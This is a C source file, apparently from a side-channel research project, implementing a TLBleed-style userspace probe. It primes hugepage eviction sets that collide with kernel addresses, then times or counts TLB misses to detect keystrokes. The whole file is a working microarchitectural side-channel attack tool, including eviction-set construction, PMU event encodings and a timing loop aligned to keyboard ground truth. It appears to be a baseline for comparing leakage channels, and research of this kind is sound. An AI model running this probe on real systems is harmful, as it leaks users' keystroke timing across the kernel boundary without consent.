/*
 * tlb_probe.c -- naive userspace TLB eviction-set probe (TLBleed style), the
 * head-to-head baseline for the page-size-predictor channel
 * (key_stroke_probe) at detecting keystrokes.
 *
 * Per kernel target, mmap one user 2MB hugepage per way, all sharing the
 * target's set. Each round: prime the evset -> wait a gap -> re-walk it. If the
 * kernel touched a colliding 2MB page during the gap it displaced one of ours
 * and the re-walk pays for it.
 *
 * Geometry used below (measured, Lion Cove P-core):
 *   L1 dTLB-2M    8 sets x 4 ways, index VA[24:22]
 *   L2 sTLB-2M  128 sets x 8 ways, index VA[27:21]      (VA[24:22] is a subset)
 *
 * Latency is in TSC TICKS, not core cycles, and carries a large per-slot
 * constant -- threshold each slot against its OWN floor.
 *
 * CSV output matches key_stroke_probe (mono_start_abs / slots /
 * t,<value>_i..,count_above) so python/plot_keydrown.py reads both.
 * CLOCK_MONOTONIC is stamped tight against the TSC origin so t aligns with the
 * kbd_log ground-truth trace.
 *
 * Usage:  [EVSET=stlb|l1] [METRIC=lat|miss|l1] [WAYS=n] ./tlb_probe [cpu]
 *                    [threshold] [irq] [gap_ms] [targets] [duration_s]
 * irq is accepted and ignored (the keyboard IRQ is already steered by
 * lib/pin_kbd_core.sh).
 * Targets file lines: "<kernel_VA_hex> 2MB <name> [match_bits] [threshold]".
 *
 * Prereq (no sudo needed if the pool is reserved and rdpmc is allowed):
 *   sudo sysctl -w vm.nr_hugepages=128
 */
#define _GNU_SOURCE
#include <ctype.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>
#include <x86intrin.h>

/* ---------------------------------------------------------------- *
 * Eviction-set geometry, selected by env EVSET.
 *   stlb (default): 8 pages/slot, 256MB apart -- exactly fills an sTLB-2M set.
 *   l1:             4 pages/slot,  32MB apart -- fills an L1 dTLB-2M set and
 *                   scatters over 4 sTLB sets, so it never stresses the sTLB.
 * Because VA[24:22] is a subset of VA[27:21], a stlb slot's pages also share
 * one L1 set: at WAYS=n that is n pages in 4 ways => n-4 L1 misses per round at
 * idle. METRIC=l1 reads exactly that, which is the ground truth the event
 * encodings below are validated against.
 * ---------------------------------------------------------------- */
#define MAX_WAYS 8
#define HUGEPAGE_2MB (2UL << 20)

struct tlb_geometry {
  const char *name;
  const char *index_bits;
  int shift;
  unsigned mask; /* (mask+1) sets */
  int ways;      /* = pages per eviction set, so one evset fills one set */
};

#define GEOM_STLB_2M {"L2 sTLB-2M", "VA[27:21]", 21, 0x7fu, 8}

#define GEOM_DTLB_2M {"L1 dTLB-2M", "VA[24:22]", 22, 0x07u, 4}

/* Set once from EVSET before any set index is computed, then read-only. */
static struct tlb_geometry g_geom = GEOM_STLB_2M;

/* Distance between two VAs with the same set index: (mask+1) << shift, i.e.
 * 128<<21 = 256MB for the sTLB, 8<<22 = 32MB for the L1. */
static inline uintptr_t set_period(void) {
  return ((uintptr_t)g_geom.mask + 1) << g_geom.shift;
}

static inline unsigned set_of(uintptr_t va) {
  return (unsigned)((va >> g_geom.shift) & g_geom.mask);
}

/* ---------------------------------------------------------------- *
 * Limits
 * ---------------------------------------------------------------- */
#define MAX_SLOTS 32
#define MAX_SAMPLES (1 << 24)
#define NAME_LEN 40

#ifndef MAP_HUGE_2MB
#define MAP_HUGE_2MB (21 << 26)
#endif
#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000 /* Linux 4.17+: fail, don't clobber */
#endif

/* ---------------------------------------------------------------- *
 * Lion Cove cpu_core PMU events, counted in user mode via rdpmc.
 *
 * An L1 dTLB-2M eviction resolves as either STLB_HIT (still in the second
 * level) or WALK (not), so STLB_HIT + WALK counts every L1 eviction while WALK
 * alone counts only what left both levels.
 *
 * ENCODINGS ARE ASYMMETRIC ON PURPOSE -- do not "tidy" them. EV_WALK must carry
 * NO extended-umask bits (config 40-41); setting them inflates the count ~4x.
 * EV_STLB_HIT must KEEP them. Verify any change by checking that METRIC=l1
 * reads exactly WAYS-4 at idle for every WAYS.
 * ---------------------------------------------------------------- */
#define EV_WALK 0x000000000e12ULL    /* dtlb_load_misses.walk_completed */
#define EV_STLB_HIT 0x30000002012ULL /* dtlb_load_misses.stlb_hit */

/* ---------------------------------------------------------------- *
 * Types
 * ---------------------------------------------------------------- */
enum metric {
  METRIC_LATENCY, /* rdtsc TICKS to re-walk the evset (not core cycles) */
  METRIC_WALK,    /* our pages that missed BOTH levels */
  METRIC_L1,      /* our pages evicted from L1 (stlb_hit + walk) */
};

typedef struct perf_event_mmap_page *pmc; /* rdpmc self-monitoring page */

struct counters {
  pmc walk;
  pmc stlb_hit;
};

struct slot {
  uintptr_t kernel_va;  /* target we are trying to collide with */
  char name[NAME_LEN];  /* label, echoed into the CSV header */
  unsigned set;         /* set_of(kernel_va) */
  uint32_t threshold;   /* 0 = use the global default */
  void *page[MAX_WAYS]; /* g_geom.ways of them, filling that set */
};

struct sample {
  double t;                  /* seconds since the TSC origin */
  uint16_t value[MAX_SLOTS]; /* per-slot metric, saturating */
  uint8_t n_above;           /* slots at or over their threshold */
};

struct config {
  int cpu;
  enum metric metric;
  uint32_t threshold; /* default, for slots that specify none */
  double gap_ms;
  double duration_s;
  const char *targets_path;
};

/* ---------------------------------------------------------------- *
 * Small primitives
 * ---------------------------------------------------------------- */
static inline void fence(void) { asm volatile("mfence" ::: "memory"); }

static inline uint64_t rdtsc_fenced(void) {
  uint32_t lo, hi;
  asm volatile("mfence\n\trdtsc\n\tmfence" : "=a"(lo), "=d"(hi)::"memory");
  return ((uint64_t)hi << 32) | lo;
}

static double measure_tsc_ghz(void) {
  uint64_t t0 = rdtsc_fenced();
  struct timespec ts = {0, 50 * 1000 * 1000};
  nanosleep(&ts, NULL);
  return (double)(rdtsc_fenced() - t0) / 5e7;
}

static int pin_to_cpu(int cpu) {
  cpu_set_t set;
  CPU_ZERO(&set);
  CPU_SET(cpu, &set);
  return sched_setaffinity(0, sizeof set, &set);
}

/* ---------------------------------------------------------------- *
 * PMU
 * ---------------------------------------------------------------- */
static inline uint64_t rdpmc_at(uint32_t index) {
  uint32_t lo, hi;
  asm volatile("rdpmc" : "=a"(lo), "=d"(hi) : "c"(index));
  return ((uint64_t)hi << 32) | lo;
}

static inline uint64_t pmc_read(pmc counter) {
  uint32_t i = counter ? counter->index : 0;
  return i ? rdpmc_at(i - 1) : 0;
}

/* Open one raw event on this thread and map its rdpmc page. */
static pmc pmc_open(uint64_t event) {
  struct perf_event_attr attr = {0};
  attr.type = PERF_TYPE_RAW;
  attr.config = event;
  attr.size = sizeof attr;
  attr.exclude_kernel = 1;
  attr.exclude_hv = 1;
  attr.pinned = 1;

  int fd = syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
  if (fd < 0) {
    perror("perf_event_open");
    return NULL;
  }
  void *p = mmap(NULL, 4096, PROT_READ, MAP_SHARED, fd, 0);
  if (p == MAP_FAILED) {
    perror("mmap perf page");
    return NULL;
  }
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

  pmc counter = p;
  if (counter->index == 0) {
    fprintf(stderr, "[err] rdpmc not allowed (need paranoid<=2 and cpu_core "
                    "rdpmc enabled)\n");
    return NULL;
  }
  return counter;
}

static int open_counters(enum metric metric, struct counters *out) {
  if (metric == METRIC_WALK || metric == METRIC_L1)
    if (!(out->walk = pmc_open(EV_WALK)))
      return -1;
  if (metric == METRIC_L1)
    if (!(out->stlb_hit = pmc_open(EV_STLB_HIT)))
      return -1;
  return 0;
}

/* ---------------------------------------------------------------- *
 * Targets file
 * ---------------------------------------------------------------- */
static int read_targets(const char *path, struct slot *slots, int max) {
  FILE *f = fopen(path, "r");
  if (!f) {
    perror(path);
    return -1;
  }
  char line[256];
  int n = 0;
  while (n < max && fgets(line, sizeof line, f)) {
    char *p = line;
    while (isspace(*p))
      p++;
    if (*p == '#' || *p == '\0')
      continue;

    uintptr_t va;
    char size[16] = {0}, name[NAME_LEN] = {0};
    int match_bits = 21, threshold = 0; /* match_bits is the predictor's; unused */
    if (sscanf(p, "%lx %15s %39s %d %d", &va, size, name, &match_bits,
               &threshold) < 3)
      continue;
    if (strcmp(size, "2MB") != 0) {
      fprintf(stderr, "[skip non-2MB] %s\n", name);
      continue;
    }
    slots[n].kernel_va = va;
    snprintf(slots[n].name, sizeof slots[n].name, "%s", name);
    slots[n].threshold = (uint32_t)threshold;
    slots[n].set = set_of(va);
    n++;
  }
  fclose(f);
  return n;
}

/* Two slots on one set put 2*ways pages in a ways-way set: they evict each
 * other and both saturate. Hardware limit, not a measurement artifact. */
static void warn_on_shared_sets(const struct slot *slots, int n) {
  for (int i = 0; i < n; i++)
    for (int j = i + 1; j < n; j++)
      if (slots[i].set == slots[j].set)
        fprintf(stderr,
                "[WARN] slots '%s' and '%s' share %s set %u (%s) -> they will "
                "self-evict/SATURATE. Pick distinct %s.\n",
                slots[i].name, slots[j].name, g_geom.name, slots[i].set,
                g_geom.index_bits, g_geom.index_bits);
}

/* ---------------------------------------------------------------- *
 * Eviction sets
 *
 * Each slot gets g_geom.ways hugepages whose VAs all carry the target's set
 * index. Candidate VAs sit set_period() apart, which preserves it, so we
 * walk the ladder until enough of them map. A slot's window is sized to hold
 * every candidate it might try, so one slot can never land on another's VA.
 * ---------------------------------------------------------------- */
static int map_evsets(struct slot *slots, int n) {
  const uintptr_t base = 0x100000000UL; /* 4GB, clear of the heap */
  const uintptr_t period = set_period();
  const int candidates = g_geom.ways + 8; /* +8 = mmap retry headroom */
  const uintptr_t window = (uintptr_t)candidates * period;

  for (int s = 0; s < n; s++) {
    uintptr_t slot_base = base + (uintptr_t)s * window;
    uintptr_t offset = (uintptr_t)slots[s].set << g_geom.shift;
    int mapped = 0;

    for (int k = 0; k < candidates && mapped < g_geom.ways; k++) {
      uintptr_t va = slot_base + (uintptr_t)k * period + offset;
      if (set_of(va) != slots[s].set)
        continue;

      /* MAP_FIXED_NOREPLACE: fail and retry the next candidate rather than
       * silently clobbering whatever already lives at this hard-coded VA. */
      void *p = mmap((void *)va, HUGEPAGE_2MB, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE |
                         MAP_HUGETLB | MAP_HUGE_2MB,
                     -1, 0);
      if (p == MAP_FAILED)
        continue;
      if (p != (void *)va) { /* kernel too old to honour NOREPLACE */
        munmap(p, HUGEPAGE_2MB);
        continue;
      }
      *(volatile uint8_t *)p = 0; /* fault it in now, not mid-measurement */
      slots[s].page[mapped++] = p;
    }

    if (mapped < g_geom.ways) {
      fprintf(stderr, "[err] slot %d (%s): only %d/%d hugepages\n", s,
              slots[s].name, mapped, g_geom.ways);
      return -1;
    }
  }
  return 0;
}

/* ---------------------------------------------------------------- *
 * Measurement
 * ---------------------------------------------------------------- */
static inline void touch_evset(const struct slot *slot) {
  for (int k = 0; k < g_geom.ways; k++)
    *(volatile uint8_t *)slot->page[k];
}

/* Re-walk one evset and return the chosen metric for it. */
static uint64_t sample_slot(const struct slot *slot, enum metric metric,
                            const struct counters *c) {
  switch (metric) {
  case METRIC_LATENCY: {
    fence();
    uint64_t start = rdtsc_fenced();
    touch_evset(slot);
    return rdtsc_fenced() - start;
  }
  case METRIC_WALK: {
    uint64_t before = pmc_read(c->walk);
    fence();
    touch_evset(slot);
    fence();
    return pmc_read(c->walk) - before;
  }
  case METRIC_L1: {
    uint64_t hits = pmc_read(c->stlb_hit), walks = pmc_read(c->walk);
    fence();
    touch_evset(slot);
    fence();
    return (pmc_read(c->stlb_hit) - hits) + (pmc_read(c->walk) - walks);
  }
  }
  return 0;
}

/* Prime every evset, idle for the gap, re-walk each and record. Returns the
 * number of rounds completed. */
static int run_probe(const struct config *cfg, const struct slot *slots, int n,
                     const struct counters *c, struct sample *out, double ghz,
                     uint64_t t_start) {
  uint64_t gap_cycles = (uint64_t)(cfg->gap_ms * 1e6 * ghz);
  uint64_t t_stop = t_start + (uint64_t)(cfg->duration_s * 1e9 * ghz);
  int rounds = 0;

  while (rounds < MAX_SAMPLES) {
    uint64_t now = rdtsc_fenced();
    if (now >= t_stop)
      break;

    for (int s = 0; s < n; s++)
      touch_evset(&slots[s]);

    /* Exposure window opens once every evset is primed.  Stamp HERE, not after
     * the gap: key_stroke_probe stamps events[].tsc = prime_tsc, so a sample
     * means "[t, t+gap]" in both arms, and a one-sided matcher ("t <= g <=
     * t+win", the convention this channel is scored with) then looks in the
     * direction the exposure actually lies.  Stamping after the gap would make
     * a sample mean "[t-gap, t]" -- a full gap of misalignment in the wrong
     * direction, which does not fail loudly, it just reads as "the channel does
     * not work".
     * The gap is measured from prime_tsc rather than from `now` so the prime
     * cost is not charged against it. */
    uint64_t prime_tsc = rdtsc_fenced();
    uint64_t until = prime_tsc + gap_cycles;
    while (rdtsc_fenced() < until) {
    }

    struct sample *sample = &out[rounds];
    sample->t = (double)(prime_tsc - t_start) / (ghz * 1e9);
    sample->n_above = 0;
    for (int s = 0; s < n; s++) {
      uint64_t v = sample_slot(&slots[s], cfg->metric, c);
      sample->value[s] = (uint16_t)(v > UINT16_MAX ? UINT16_MAX : v);
      uint32_t thr = slots[s].threshold ? slots[s].threshold : cfg->threshold;
      if (v >= thr)
        sample->n_above++;
    }
    rounds++;
  }
  return rounds;
}

/* ---------------------------------------------------------------- *
 * Output
 * ---------------------------------------------------------------- */
static const char *metric_label(enum metric m) {
  switch (m) {
  case METRIC_LATENCY:
    return "lat(rewalk TSC ticks)";
  case METRIC_L1:
    return "l1(L1-DTLB evict = stlb_hit+walk)";
  default:
    return "miss(walk = L1 miss AND sTLB miss)";
  }
}

static const char *metric_csv_name(enum metric m) {
  switch (m) {
  case METRIC_LATENCY:
    return "latency-tsc-ticks";
  case METRIC_L1:
    return "L1-evict-count";
  default:
    return "walk-count(L2evict)";
  }
}

/* What this run actually observes, recorded in the CSV so a capture cannot be
 * mislabelled later. */
static const char *detector_label(enum metric m) {
  if (m == METRIC_LATENCY)
    return "L1-dTLB-2M-eviction selectivity=VA[24:22]/8sets";
  if (g_geom.shift == 22)
    return "L1-dTLB-2M-eviction selectivity=VA[24:22]/8sets";
  if (g_geom.ways < 8)
    return "sTLB-2M-eviction selectivity=VA[27:21]/128sets UNDERFILLED-SET";
  return "sTLB-2M-eviction selectivity=VA[27:21]/128sets";
}

/* Columns are named miss_%d (not lat_%d) to match the predictor probe's header, so the
 * same analyzers parse both channels. A column holds whatever METRIC selected
 * -- the same overloading key_stroke_probe has. */
static void write_csv(const struct config *cfg, const struct slot *slots, int n,
                      const struct sample *samples, int rounds,
                      double mono_start) {
  printf("# mono_start_abs=%.9f\n", mono_start);
  printf("# evset=%s %s %uset x %dway  detects=%s\n", g_geom.name,
         g_geom.index_bits, g_geom.mask + 1, g_geom.ways,
         detector_label(cfg->metric));
  printf(
      "# n_slots=%d  threshold=%u  gap_ms=%g  evict_per_slot=%d  metric=%s\n",
      n, cfg->threshold, cfg->gap_ms, g_geom.ways,
      metric_csv_name(cfg->metric));

  printf("# slots:");
  for (int s = 0; s < n; s++)
    printf(" %s", slots[s].name);
  printf("\n");

  printf("t");
  for (int s = 0; s < n; s++)
    printf(",miss_%d", s);
  printf(",count_above\n");

  for (int i = 0; i < rounds; i++) {
    printf("%.9f", samples[i].t);
    for (int s = 0; s < n; s++)
      printf(",%u", samples[i].value[s]);
    printf(",%u\n", samples[i].n_above);
  }
}

/* ---------------------------------------------------------------- *
 * main
 * ---------------------------------------------------------------- */
/* Must run before read_targets(), which computes each slot's set index. */
static void select_geometry(const char *env) {
  const struct tlb_geometry stlb = GEOM_STLB_2M, l1 = GEOM_DTLB_2M;
  g_geom = (env && !strcmp(env, "l1")) ? l1 : stlb;

  /* WAYS=n overrides the way count. It must match METRIC (see the file header):
   * n=8 fills the sTLB set, required for METRIC=miss|l1; n=4 fits both levels
   * with a zero floor, the operating point for METRIC=lat. MAX_WAYS caps it at
   * the real associativity -- raise it only to over-fill deliberately, which is
   * a validation move, not a measurement one. */
  const char *w = getenv("WAYS");
  if (w && *w) { /* an exported-but-empty WAYS means "unset", not 0 */
    int n = atoi(w);
    if (n < 1 || n > MAX_WAYS) {
      fprintf(stderr, "[err] WAYS=%s out of range 1..%d\n", w, MAX_WAYS);
      exit(1);
    }
    g_geom.ways = n;
  }
}

static enum metric parse_metric(const char *env) {
  if (env && !strcmp(env, "lat"))
    return METRIC_LATENCY;
  if (env && !strcmp(env, "l1"))
    return METRIC_L1;
  return METRIC_WALK;
}

int main(int argc, char *argv[]) {
  struct config cfg = {
      .cpu = (argc >= 2) ? atoi(argv[1]) : 5,
      .threshold = (argc >= 3) ? (uint32_t)atoi(argv[2]) : 1,
      /* argv[3] is an IRQ number: accepted and ignored, the keyboard IRQ is
       * steered by lib/pin_kbd_core.sh */
      .gap_ms = (argc >= 5) ? atof(argv[4]) : 0.05,
      .targets_path = (argc >= 6) ? argv[5] : "targets.txt",
      .duration_s = (argc >= 7) ? atof(argv[6]) : 10.0,
      .metric = parse_metric(getenv("METRIC")),
  };

  select_geometry(getenv("EVSET"));

  static struct slot slots[MAX_SLOTS];
  int n_slots = read_targets(cfg.targets_path, slots, MAX_SLOTS);
  if (n_slots <= 0) {
    fprintf(stderr, "[err] no targets in %s\n", cfg.targets_path);
    return 1;
  }

  fprintf(stderr,
          "[tlb_probe] %d slots, evset=%s %s (%u sets x %d ways), metric=%s, "
          "gap=%g ms, evict/slot=%d\n  detects: %s\n",
          n_slots, g_geom.name, g_geom.index_bits, g_geom.mask + 1, g_geom.ways,
          metric_label(cfg.metric), cfg.gap_ms, g_geom.ways,
          detector_label(cfg.metric));
  for (int s = 0; s < n_slots; s++)
    fprintf(stderr, "[slot %d] %-16s kernel 0x%012lx  set(%s)=%u\n", s,
            slots[s].name, slots[s].kernel_va, g_geom.index_bits, slots[s].set);
  warn_on_shared_sets(slots, n_slots);

  if (pin_to_cpu(cfg.cpu) < 0) {
    perror("sched_setaffinity");
    return 1;
  }

  struct counters counters = {0};
  if (open_counters(cfg.metric, &counters) < 0)
    return 1;

  if (map_evsets(slots, n_slots) < 0) {
    fprintf(stderr,
            "  hint: echo %d | sudo tee "
            "/sys/kernel/mm/hugepages/hugepages-2048kB/nr_hugepages\n",
            n_slots * g_geom.ways + 8);
    return 1;
  }

  struct sample *samples =
      mmap(NULL, sizeof(struct sample) * MAX_SAMPLES, PROT_READ | PROT_WRITE,
           MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
  if (samples == MAP_FAILED) {
    perror("mmap samples");
    return 1;
  }

  double ghz = measure_tsc_ghz();

  /* Stamp CLOCK_MONOTONIC tight against the TSC origin -- no I/O in between --
   * so sample t values align with the ftrace arrival trace. */
  struct timespec ts0;
  clock_gettime(CLOCK_MONOTONIC, &ts0);
  uint64_t t_start = rdtsc_fenced();
  double mono_start = ts0.tv_sec + ts0.tv_nsec * 1e-9;

  fprintf(stderr, "[calib] TSC=%.3fGHz gap=%lu cyc  >>> START %.1fs\n", ghz,
          (uint64_t)(cfg.gap_ms * 1e6 * ghz), cfg.duration_s);

  int rounds =
      run_probe(&cfg, slots, n_slots, &counters, samples, ghz, t_start);

  double elapsed = (double)(rdtsc_fenced() - t_start) / (ghz * 1e9);
  fprintf(stderr, "<<< STOP elapsed %.3fs events=%d rate=%.0f rounds/s\n",
          elapsed, rounds, rounds / elapsed);

  write_csv(&cfg, slots, n_slots, samples, rounds, mono_start);
  return 0;
}
